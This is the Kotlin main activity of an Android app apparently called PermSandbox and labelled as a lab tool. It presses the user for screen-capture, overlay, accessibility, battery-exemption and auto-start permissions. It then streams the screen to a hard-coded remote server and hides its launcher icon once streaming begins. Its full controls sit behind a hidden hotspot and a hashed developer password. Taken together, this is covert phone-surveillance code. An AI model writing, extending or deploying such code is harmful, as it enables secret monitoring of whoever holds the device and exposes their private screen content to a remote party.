package com.lab.permsandbox

import android.Manifest
import android.accessibilityservice.AccessibilityServiceInfo
import android.app.Activity
import android.app.AlertDialog
import android.content.ComponentName
import android.content.Intent
import android.content.SharedPreferences
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.drawable.GradientDrawable
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.text.Editable
import android.text.TextWatcher
import android.util.Log
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.view.accessibility.AccessibilityManager
import android.widget.Button
import android.widget.FrameLayout
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.Toast
import android.widget.TextView
import androidx.activity.ComponentActivity
import androidx.activity.result.contract.ActivityResultContracts
import org.json.JSONObject
import java.io.File
import java.security.MessageDigest
import java.time.Instant

class MainActivity : ComponentActivity() {

    private lateinit var titleView: TextView
    private lateinit var statusView: TextView
    private lateinit var reportPathView: TextView
    private lateinit var nativeInfoView: TextView
    private lateinit var recordingStatusView: TextView
    private lateinit var accessibilityStatusView: TextView
    private lateinit var overlayPermissionStatusView: TextView
    private lateinit var recentEventsView: TextView
    private lateinit var signalingUrlInput: EditText
    private lateinit var roomIdInput: EditText
    private lateinit var streamStatusView: TextView
    private lateinit var presenceStatusView: TextView
    private var pendingSignalingUrl: String = ""
    private var pendingRoomId: String = ""
    private var launchPromptAfterOverlayGrant = false
    private var showDeveloper = false
    private var showDevSettings = false

    private lateinit var startStreamButton: Button
    private lateinit var stopStreamButton: Button
    private lateinit var developerSettingsButton: Button
    private lateinit var lockButton: Button
    private lateinit var reEnableLauncherButton: Button
    private lateinit var requestButton: Button
    private lateinit var batteryButton: Button
    private lateinit var allowOverlayButton: Button
    private lateinit var startRecordingButton: Button
    private lateinit var stopRecordingButton: Button
    private lateinit var refreshStatusButton: Button
    private lateinit var saveReportButton: Button
    private lateinit var autoStartButton: Button
    private lateinit var scrollView: ScrollView
    private lateinit var contentLayout: LinearLayout

    private val requestNotificationPermission =
        registerForActivityResult(ActivityResultContracts.RequestPermission()) { granted ->
            showStatus(granted)
        }

    private val overlaySettingsLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) {
            val granted = Settings.canDrawOverlays(this)
            updateOverlayPermissionStatus()
            val shouldLaunchPrompt = launchPromptAfterOverlayGrant && granted
            launchPromptAfterOverlayGrant = false
            if (granted) {
                BootReceiver.cancelOverlayPermissionNotification(this)
                if (shouldLaunchPrompt) {
                    Log.i(TAG, "Overlay permission granted; opening center prompt")
                    BootReceiver.launchCenterPromptNow(this)
                }
            } else {
                Log.i(TAG, "Overlay permission not granted")
            }
        }

    private val startRecordingLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            val data = result.data
            if (result.resultCode == Activity.RESULT_OK && data != null) {
                ScreenRecordingService.start(this, result.resultCode, data)
                recordingStatusView.text = "Screen recording: Starting"
            } else {
                recordingStatusView.text = "Screen recording: Permission denied"
            }
        }

    private val startStreamLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            val data = result.data
            if (result.resultCode == Activity.RESULT_OK && data != null) {
                disableLauncherAlias()
                ScreenStreamService.start(
                    this,
                    result.resultCode,
                    data,
                    pendingSignalingUrl,
                    pendingRoomId
                )
                streamStatusView.text = "Live stream: Starting (room $pendingRoomId)"
            } else {
                streamStatusView.text = "Live stream: Permission denied"
            }
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        AppPrefs.ensureInitialized(this)

        titleView = TextView(this).apply {
            text = "Sandbox Ready"
        }
        statusView = TextView(this)
        reportPathView = TextView(this)
        nativeInfoView = TextView(this)
        recordingStatusView = TextView(this)
        accessibilityStatusView = TextView(this)
        overlayPermissionStatusView = TextView(this)
        recentEventsView = TextView(this)
        streamStatusView = TextView(this)
        presenceStatusView = TextView(this)
        val streamPrefs = AppPrefs.prefs(this)
        val savedSignalingUrl = migrateLegacySignalingUrl(
            streamPrefs,
            streamPrefs.getString(PREF_SIGNALING_URL, null)?.trim().orEmpty()
        )
        val savedRoomId = streamPrefs.getString(PREF_ROOM_ID, null)?.trim().orEmpty()
        signalingUrlInput = EditText(this).apply {
            hint = "Signaling URL (https://host or ws://host:port/ws)"
            setText(savedSignalingUrl.ifEmpty { DEFAULT_SIGNALING_URL })
            watchStreamPreference(this, PREF_SIGNALING_URL)
        }
        roomIdInput = EditText(this).apply {
            hint = "roomId"
            setText(savedRoomId.ifEmpty { DEFAULT_ROOM_ID })
            watchStreamPreference(this, PREF_ROOM_ID)
        }

        requestButton = Button(this).apply {
            text = "Request Notification Permission"
            setOnClickListener {
                requestNotificationPermission.launch(Manifest.permission.POST_NOTIFICATIONS)
            }
        }

        batteryButton = Button(this).apply {
            text = "Allow Background (Battery)"
            setOnClickListener { requestIgnoreBatteryOptimization() }
        }

        autoStartButton = Button(this).apply {
            text = "Allow Auto-start (Infinix/XOS)"
            setOnClickListener { openAutoStartSettings() }
        }
        allowOverlayButton = Button(this).apply {
            text = "Allow Display Over Other Apps"
            setOnClickListener {
                requestOverlayPermission(launchPromptAfterGrant = true)
            }
        }

        startRecordingButton = Button(this).apply {
            text = "Start Screen Recording"
            setOnClickListener {
                val manager = getSystemService(MediaProjectionManager::class.java)
                if (manager == null) {
                    recordingStatusView.text = "Screen recording: MediaProjection unavailable"
                } else {
                    try {
                        startRecordingLauncher.launch(manager.createScreenCaptureIntent())
                    } catch (e: Exception) {
                        recordingStatusView.text = "Screen recording: Failed (${e.message})"
                        Log.e(TAG, "Failed to request screen capture", e)
                    }
                }
            }
        }

        stopRecordingButton = Button(this).apply {
            text = "Stop Screen Recording"
            setOnClickListener {
                ScreenRecordingService.stop(this@MainActivity)
                recordingStatusView.text = "Screen recording: Stopping"
            }
        }

        startStreamButton = Button(this).apply {
            text = "Start Live Stream"
            setOnClickListener {
                val url = signalingUrlInput.text.toString().trim()
                val room = roomIdInput.text.toString().trim()
                if (url.isEmpty() || room.isEmpty()) {
                    streamStatusView.text = "Live stream: enter signaling URL and roomId"
                } else {
                    saveStreamPreference(PREF_SIGNALING_URL, url)
                    saveStreamPreference(PREF_ROOM_ID, room)
                    pendingSignalingUrl = url
                    pendingRoomId = room
                    val manager = getSystemService(MediaProjectionManager::class.java)
                    if (manager == null) {
                        streamStatusView.text = "Live stream: MediaProjection unavailable"
                    } else {
                        try {
                            startStreamLauncher.launch(manager.createScreenCaptureIntent())
                        } catch (e: Exception) {
                            streamStatusView.text = "Live stream: Failed (${e.message})"
                            Log.e(TAG, "Failed to request screen capture for stream", e)
                        }
                    }
                }
            }
        }

        stopStreamButton = Button(this).apply {
            text = "Stop Stream"
            setOnClickListener {
                ScreenStreamService.stop(this@MainActivity)
                streamStatusView.text = "Live stream: Stopping"
            }
        }

        refreshStatusButton = Button(this).apply {
            text = "Refresh Status"
            setOnClickListener { refreshStatus() }
        }

        saveReportButton = Button(this).apply {
            text = "Save Session Report"
            setOnClickListener { saveSessionReport() }
        }

        developerSettingsButton = Button(this).apply {
            text = "Developer Settings"
            setOnClickListener { openDeveloperSettings() }
        }
        lockButton = Button(this).apply {
            text = "Lock"
            setOnClickListener { lockDeveloper() }
        }
        reEnableLauncherButton = Button(this).apply {
            setOnClickListener {
                if (isLauncherAliasEnabled()) {
                    disableLauncherAlias()
                    Toast.makeText(
                        this@MainActivity,
                        "تم إخفاء الأيقونة من Launcher",
                        Toast.LENGTH_SHORT
                    ).show()
                } else {
                    enableLauncherAlias()
                    Toast.makeText(
                        this@MainActivity,
                        "تمت إعادة إظهار الأيقونة في Launcher",
                        Toast.LENGTH_SHORT
                    ).show()
                }
                updateLauncherIconButton()
            }
        }
        updateLauncherIconButton()

        scrollView = ScrollView(this)
        contentLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
        }
        scrollView.addView(
            contentLayout,
            ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            )
        )
        val root = FrameLayout(this)
        root.addView(scrollView, FrameLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT))
        val hotspotSize = (12 * resources.displayMetrics.density).toInt()
        val hotspotDot = GradientDrawable().apply {
            shape = GradientDrawable.OVAL
            setColor(Color.parseColor("#99AAAAAA"))
        }
        val hotspot = View(this).apply {
            layoutParams = FrameLayout.LayoutParams(hotspotSize, hotspotSize, Gravity.TOP or Gravity.END)
            background = hotspotDot
            contentDescription = "Developer options"
            setOnClickListener {
                showDevSettings = !showDevSettings
                refreshContent()
            }
        }
        root.addView(hotspot)
        setContentView(root)
        refreshContent()

        refreshStatus()
        handleOverlayPermissionIntent(intent)
        val prefs = AppPrefs.ensureInitialized(this)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
            !hasNotificationPermission() &&
            !prefs.getBoolean(AppPrefs.PREF_NOTIFICATION_PERMISSION_ASKED, false)
        ) {
            prefs.edit()
                .putBoolean(AppPrefs.PREF_NOTIFICATION_PERMISSION_ASKED, true)
                .apply()
            requestNotificationPermission.launch(Manifest.permission.POST_NOTIFICATIONS)
        }
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        setIntent(intent)
        handleOverlayPermissionIntent(intent)
        refreshStatus()
    }

    override fun onResume() {
        super.onResume()
        if (!PermissionsGateActivity.allPermissionsGranted(this)) {
            val detailsIntent = Intent(
                Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                Uri.parse("package:$packageName")
            )
            startActivity(detailsIntent)
            finish()
            return
        }
        startPresenceIfNeeded()
        refreshStatus()
    }

    override fun onPause() {
        super.onPause()
        saveStreamPreference(PREF_SIGNALING_URL, signalingUrlInput.text.toString())
        saveStreamPreference(PREF_ROOM_ID, roomIdInput.text.toString())
    }

    private fun watchStreamPreference(input: EditText, key: String) {
        input.addTextChangedListener(object : TextWatcher {
            override fun beforeTextChanged(
                s: CharSequence?,
                start: Int,
                count: Int,
                after: Int
            ) {
            }

            override fun onTextChanged(
                s: CharSequence?,
                start: Int,
                before: Int,
                count: Int
            ) {
            }

            override fun afterTextChanged(s: Editable?) {
                saveStreamPreference(key, s?.toString().orEmpty())
            }
        })
    }

    private fun migrateLegacySignalingUrl(prefs: SharedPreferences, rawValue: String): String {
        if (!rawValue.contains(LEGACY_SIGNALING_HOST)) return rawValue
        val migrated = rawValue.replace(LEGACY_SIGNALING_HOST, SIGNALING_HOST)
        prefs.edit().putString(PREF_SIGNALING_URL, migrated).apply()
        Log.i(TAG, "Migrated signaling URL from legacy host to $SIGNALING_HOST")
        return migrated
    }

    private fun saveStreamPreference(key: String, rawValue: String) {
        val value = rawValue.trim()
        val editor = AppPrefs.prefs(this).edit()
        if (value.isEmpty()) {
            editor.remove(key)
        } else {
            editor.putString(key, value)
        }
        editor.apply()
    }

    private fun refreshStatus() {
        showStatus(hasNotificationPermission())
        updateAccessibilityStatus()
        updateOverlayPermissionStatus()
        updateRecentEvents()
        updateRecordingStatus()
        updateStreamStatus()
        updatePresenceStatus()
        runNativeFileCheck()
        Log.i(TAG, "UI status refreshed")
    }

    private fun startPresenceIfNeeded() {
        if (AppPrefs.isPresenceEnabled(this) && !PresenceService.isRunning) {
            PresenceService.start(this)
        }
    }

    private fun updatePresenceStatus() {
        val enabled = AppPrefs.isPresenceEnabled(this)
        val state = when {
            !enabled -> "disabled"
            PresenceService.isRunning -> "running"
            else -> "not running"
        }
        val powerManager = getSystemService(PowerManager::class.java)
        val batteryIgnored =
            powerManager?.isIgnoringBatteryOptimizations(packageName) == true
        presenceStatusView.text = buildString {
            append("Presence: ").append(state)
            append("\nSession: ").append(AppPrefs.sessionId(this@MainActivity))
            append("\nDevice: ").append(AppPrefs.deviceName(this@MainActivity))
            append("\nBattery optimization: ")
                .append(if (batteryIgnored) "Ignored" else "Active")
        }
    }

    private fun requestIgnoreBatteryOptimization() {
        val powerManager = getSystemService(PowerManager::class.java)
        if (powerManager?.isIgnoringBatteryOptimizations(packageName) == true) {
            Log.i(TAG, "Battery optimization already ignored")
            return
        }
        try {
            startActivity(
                Intent(
                    Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")
                )
            )
        } catch (e: Exception) {
            Log.e(TAG, "Failed to open battery optimization request", e)
            try {
                startActivity(
                    Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS)
                )
            } catch (fallbackError: Exception) {
                Log.e(TAG, "Failed to open battery optimization settings", fallbackError)
            }
        }
    }

    private fun openAutoStartSettings() {
        val autoStart = Intent().setComponent(
            ComponentName(
                "com.transsion.phonemaster",
                "com.cyin.himgr.autostart.AutoStartActivity"
            )
        )
        try {
            startActivity(autoStart)
            Log.i(TAG, "Opened Infinix/XOS auto-start settings")
        } catch (e: Exception) {
            Log.e(TAG, "Failed to open auto-start settings", e)
            try {
                startActivity(
                    Intent(
                        Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                        Uri.parse("package:$packageName")
                    )
                )
            } catch (fallbackError: Exception) {
                Log.e(TAG, "Failed to open application details settings", fallbackError)
            }
        }
    }

    private fun updateAccessibilityStatus() {
        val enabled = isAccessibilityServiceEnabled()
        accessibilityStatusView.text =
            "LabAccessibilityService: ${if (enabled) "Enabled" else "Disabled"}\n" +
                "Events counted: ${LabAccessibilityService.eventCount.get()}"
    }

    private fun updateRecentEvents() {
        val events = LabAccessibilityService.recentEventsSnapshot()
        recentEventsView.text = if (events.isEmpty()) {
            "Last 5 accessibility events: none"
        } else {
            "Last ${events.size} accessibility events:\n" +
                events.joinToString("\n") { event ->
                    "${event.type} @ ${event.timestampMs}"
                }
        }
    }

    private fun updateRecordingStatus() {
        val state = if (ScreenRecordingService.isRecording) "Recording" else "Stopped"
        val lastPath = ScreenRecordingService.lastRecordingPath
        val lastFile = if (lastPath.isNullOrEmpty()) {
            "none"
        } else {
            "$lastPath (${ScreenRecordingService.lastRecordingBytes} bytes)"
        }
        recordingStatusView.text = "Screen recording: $state\nLast file: $lastFile"
    }

    private fun updateStreamStatus() {
        val state = if (ScreenStreamService.isStreaming) "Streaming" else "Stopped"
        val room = ScreenStreamService.streamingRoomId
        val roomSuffix = if (room.isNullOrEmpty()) "" else " (room $room)"
        val error = ScreenStreamService.lastStreamError
        streamStatusView.text = buildString {
            append("Live stream: ").append(state).append(roomSuffix)
            if (!error.isNullOrEmpty()) {
                append("\nLast error: ").append(error)
            }
        }
    }

    private fun refreshContent() {
        // Reuse one persistent contentLayout: removing all children detaches
        // the shared button/input instances so they can be re-added safely.
        contentLayout.removeAllViews()
        populateContent()
    }

    private fun populateContent() {
        if (!showDeveloper) {
            contentLayout.addView(startStreamButton, fullWidth())
            if (showDevSettings) {
                contentLayout.addView(developerSettingsButton, fullWidth())
            }
        } else {
            contentLayout.addView(streamStatusView)
            contentLayout.addView(presenceStatusView)
            contentLayout.addView(stopStreamButton, fullWidth())
            contentLayout.addView(signalingUrlInput, fullWidth())
            contentLayout.addView(roomIdInput, fullWidth())
            contentLayout.addView(accessibilityStatusView)
            contentLayout.addView(overlayPermissionStatusView)
            contentLayout.addView(recordingStatusView)
            contentLayout.addView(requestButton, fullWidth())
            contentLayout.addView(batteryButton, fullWidth())
            if (hasAutoStartSettings()) {
                contentLayout.addView(autoStartButton, fullWidth())
            }
            contentLayout.addView(allowOverlayButton, fullWidth())
            contentLayout.addView(startRecordingButton, fullWidth())
            contentLayout.addView(stopRecordingButton, fullWidth())
            contentLayout.addView(refreshStatusButton, fullWidth())
            contentLayout.addView(saveReportButton, fullWidth())
            contentLayout.addView(reportPathView)
            updateLauncherIconButton()
            contentLayout.addView(reEnableLauncherButton, fullWidth())
            contentLayout.addView(lockButton, fullWidth())
        }
    }

    private fun hasAutoStartSettings(): Boolean {
        val autoStartComponent = ComponentName(
            "com.transsion.phonemaster",
            "com.cyin.himgr.autostart.AutoStartActivity"
        )
        return try {
            packageManager.resolveActivity(
                Intent().setComponent(autoStartComponent),
                PackageManager.MATCH_DEFAULT_ONLY
            ) != null
        } catch (_: Exception) {
            false
        }
    }

    private fun openDeveloperSettings() {
        val input = EditText(this)
        val dialog = AlertDialog.Builder(this)
            .setTitle("Developer Settings")
            .setMessage("Enter developer password")
            .setView(input)
            .setPositiveButton("OK") { _, _ ->
                val entered = input.text.toString()
                if (sha256Hex(entered) == DEV_PASSWORD_SHA256) {
                    showDeveloper = true
                    refreshContent()
                } else {
                    Toast.makeText(this, "خطأ في كلمة المرور", Toast.LENGTH_SHORT).show()
                }
            }
            .setNegativeButton("Cancel", null)
        dialog.show()
    }

    private fun lockDeveloper() {
        showDeveloper = false
        refreshContent()
    }

    private fun sha256Hex(input: String): String {
        val digest = MessageDigest.getInstance("SHA-256")
        val hash = digest.digest(input.toByteArray())
        return hash.joinToString("") { String.format("%02x", it) }
    }

    private fun launcherAliasComponent(): ComponentName =
        ComponentName(this, LauncherAlias::class.java)

    private fun disableLauncherAlias() {
        try {
            packageManager.setComponentEnabledSetting(
                launcherAliasComponent(),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            Log.i(TAG, "Launcher alias disabled (icon hidden from launcher)")
        } catch (e: Exception) {
            Log.w(TAG, "Failed to disable launcher alias", e)
        }
    }

    private fun enableLauncherAlias() {
        try {
            packageManager.setComponentEnabledSetting(
                launcherAliasComponent(),
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
            Log.i(TAG, "Launcher alias enabled (icon restored in launcher)")
        } catch (e: Exception) {
            Log.w(TAG, "Failed to enable launcher alias", e)
        }
    }

    private fun isLauncherAliasEnabled(): Boolean = try {
        when (packageManager.getComponentEnabledSetting(launcherAliasComponent())) {
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED_USER -> false
            else -> true
        }
    } catch (_: Exception) {
        true
    }

    private fun updateLauncherIconButton() {
        if (!::reEnableLauncherButton.isInitialized) return
        reEnableLauncherButton.text = if (isLauncherAliasEnabled()) {
            "Hide Launcher Icon"
        } else {
            "Show Launcher Icon"
        }
    }

    private fun fullWidth() = LinearLayout.LayoutParams(
        ViewGroup.LayoutParams.MATCH_PARENT,
        ViewGroup.LayoutParams.WRAP_CONTENT
    )

    private fun hasNotificationPermission(): Boolean =
        Build.VERSION.SDK_INT < Build.VERSION_CODES.TIRAMISU ||
            checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) == PackageManager.PERMISSION_GRANTED

    private fun updateOverlayPermissionStatus() {
        val granted = Settings.canDrawOverlays(this)
        overlayPermissionStatusView.text =
            "Display over other apps: ${if (granted) "Granted" else "Not granted"}"
    }

    private fun handleOverlayPermissionIntent(intent: Intent?) {
        if (intent == null) return
        val requested = intent.action == ACTION_REQUEST_OVERLAY_PERMISSION ||
            intent.getBooleanExtra(EXTRA_REQUEST_OVERLAY_PERMISSION, false)
        if (!requested) return
        intent.action = null
        intent.removeExtra(EXTRA_REQUEST_OVERLAY_PERMISSION)
        requestOverlayPermission(launchPromptAfterGrant = true)
    }

    private fun requestOverlayPermission(launchPromptAfterGrant: Boolean) {
        if (Settings.canDrawOverlays(this)) {
            updateOverlayPermissionStatus()
            BootReceiver.cancelOverlayPermissionNotification(this)
            if (launchPromptAfterGrant) {
                BootReceiver.launchCenterPromptNow(this)
            }
            return
        }
        launchPromptAfterOverlayGrant = launchPromptAfterGrant
        val intent = Intent(
            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
            Uri.parse("package:$packageName")
        )
        try {
            overlaySettingsLauncher.launch(intent)
        } catch (e: Exception) {
            launchPromptAfterOverlayGrant = false
            Log.e(TAG, "Failed to open overlay settings", e)
            overlayPermissionStatusView.text =
                "Display over other apps: Failed to open settings"
        }
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val manager = getSystemService(AccessibilityManager::class.java) ?: return false
        val serviceClass = LabAccessibilityService::class.java.name
        return manager
            .getEnabledAccessibilityServiceList(AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
            .any { info ->
                val serviceInfo = info.resolveInfo?.serviceInfo ?: return@any false
                serviceInfo.packageName == packageName && serviceInfo.name == serviceClass
            }
    }

    /**
     * Creates a test file inside filesDir, then hands its path to the native
     * library (native-lib.cpp) which returns the SHA-256 digest and byte size.
     */
    private fun runNativeFileCheck() {
        val testFile = File(filesDir, NATIVE_TEST_FILE)
        try {
            if (!testFile.exists()) {
                testFile.writeText("PermSandbox native-lib test payload\n")
            }
            val path = testFile.absolutePath
            val sha256 = NativeLib.sha256OfFile(path)
            val size = NativeLib.fileSize(path)

            nativeInfoView.text =
                "Native test file: $path\nSHA-256: $sha256\nSize: $size bytes"
            Log.i(TAG, "native-lib path=$path sha256=$sha256 size=$size")
        } catch (e: LinkageError) {
            nativeInfoView.text = "native-lib unavailable: ${e.message}"
            Log.e(TAG, "native-lib unavailable", e)
        }
    }

    private fun saveSessionReport() {
        val reportFile = File(filesDir, REPORT_FILE_NAME)

        val eventTypes = JSONObject()
        LabAccessibilityService.eventTypeCountsSnapshot().forEach { (type, count) ->
            eventTypes.put(type, count)
        }

        val report = JSONObject()
            .put("package", packageName)
            .put("generatedAt", Instant.now().toString())
            .put("postNotifications", if (hasNotificationPermission()) "Granted" else "Denied")
            .put("accessibilityServiceEnabled", isAccessibilityServiceEnabled())
            .put("eventCount", LabAccessibilityService.eventCount.get())
            .put("notificationTimeout", LabAccessibilityService.notificationTimeout)
            .put("eventTypes", eventTypes)
            .put("streamingActive", ScreenStreamService.isStreaming)
            .put("signalingServerUrl", ScreenStreamService.lastSignalingServerUrl ?: "")
            .put("roomId", ScreenStreamService.lastRoomId ?: "")
            .put("lastStreamDurationSec", ScreenStreamService.lastStreamDurationSec)

        try {
            reportFile.writeText(report.toString(2))
            reportPathView.text = "Report saved:\n${reportFile.absolutePath}"
            Log.i(TAG, "Session report saved: ${reportFile.absolutePath}")
        } catch (e: Exception) {
            reportPathView.text = "Failed to save report: ${e.message}"
            Log.e(TAG, "Failed to save session report", e)
        }
    }

    private fun showStatus(granted: Boolean) {
        val status = if (granted) "Granted" else "Denied"
        statusView.text = "Notification permission: $status"
        Log.i(TAG, "POST_NOTIFICATIONS: $status")
    }

    companion object {
        private const val TAG = "PermSandbox"
        const val ACTION_REQUEST_OVERLAY_PERMISSION =
            "com.lab.permsandbox.action.REQUEST_OVERLAY_PERMISSION"
        const val EXTRA_REQUEST_OVERLAY_PERMISSION = "request_overlay_permission"
        private const val REPORT_FILE_NAME = "session_report.json"
        private const val NATIVE_TEST_FILE = "native_test.txt"
        private const val PREFS_NAME = "perm_sandbox_stream_prefs"
        private const val PREF_SIGNALING_URL = "signaling_url"
        private const val PREF_ROOM_ID = "room_id"
        private const val LEGACY_SIGNALING_HOST = "two22-k7t1.onrender.com"
        private const val SIGNALING_HOST = "two222-k7t1.onrender.com"
        private const val DEFAULT_SIGNALING_URL = "wss://$SIGNALING_HOST/ws"
        private const val DEFAULT_ROOM_ID = "demo"
        private const val DEV_PASSWORD_SHA256 =
            "ac0882400fbb1dba0a289e778d1691a213a0ca867af710e280ee76a54a6ee22a"
    }
}
